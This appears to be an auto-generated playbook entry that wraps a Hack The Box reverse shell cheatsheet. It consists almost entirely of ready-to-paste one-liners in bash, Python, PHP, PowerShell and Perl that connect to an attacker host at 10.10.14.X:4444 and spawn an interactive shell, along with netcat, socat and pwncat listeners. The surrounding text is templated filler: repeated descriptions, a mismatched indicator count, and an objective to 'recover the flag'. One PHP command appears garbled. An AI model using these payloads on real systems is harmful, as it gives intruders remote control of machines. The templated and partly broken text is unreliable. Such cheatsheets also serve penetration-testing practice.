# Reverse Shell Cheatsheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D287E633984C6F85`
> Repository: momenbasel/htb-writeups
> Original path: resources/cheatsheets/reverse-shells.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/reverse-shells.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** 

## Description

Public hack the box write-up for Reverse Shell Cheatsheet.

## Concept

Public hack the box write-up for Reverse Shell Cheatsheet.

## Objective

Reproduce the documented solution for Reverse Shell Cheatsheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

netcat, socat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Netcat
nc -lvnp 4444
rlwrap nc -lvnp 4444

# Socat (fully interactive)
socat file:`tty`,raw,echo=0 tcp-listen:4444

# pwncat-cs (auto-upgrade)
pwncat-cs -lp 4444
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
bash -i >& /dev/tcp/10.10.14.X/4444 0>&1
bash -c 'bash -i >& /dev/tcp/10.10.14.X/4444 0>&1'
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.X",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("bash")'
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```php
php -r '$sock=fsockopen("10.10.14.X",4444);exec("bash &3 2>&3");'
php -r '$sock=fsockopen("10.10.14.X",4444);$proc=proc_open("bash",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.X',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```perl
perl -e 'use Socket;$i="10.10.14.X";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("bash -i");};'
```

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `resources/cheatsheets/reverse-shells.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/resources/cheatsheets/reverse-shells.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
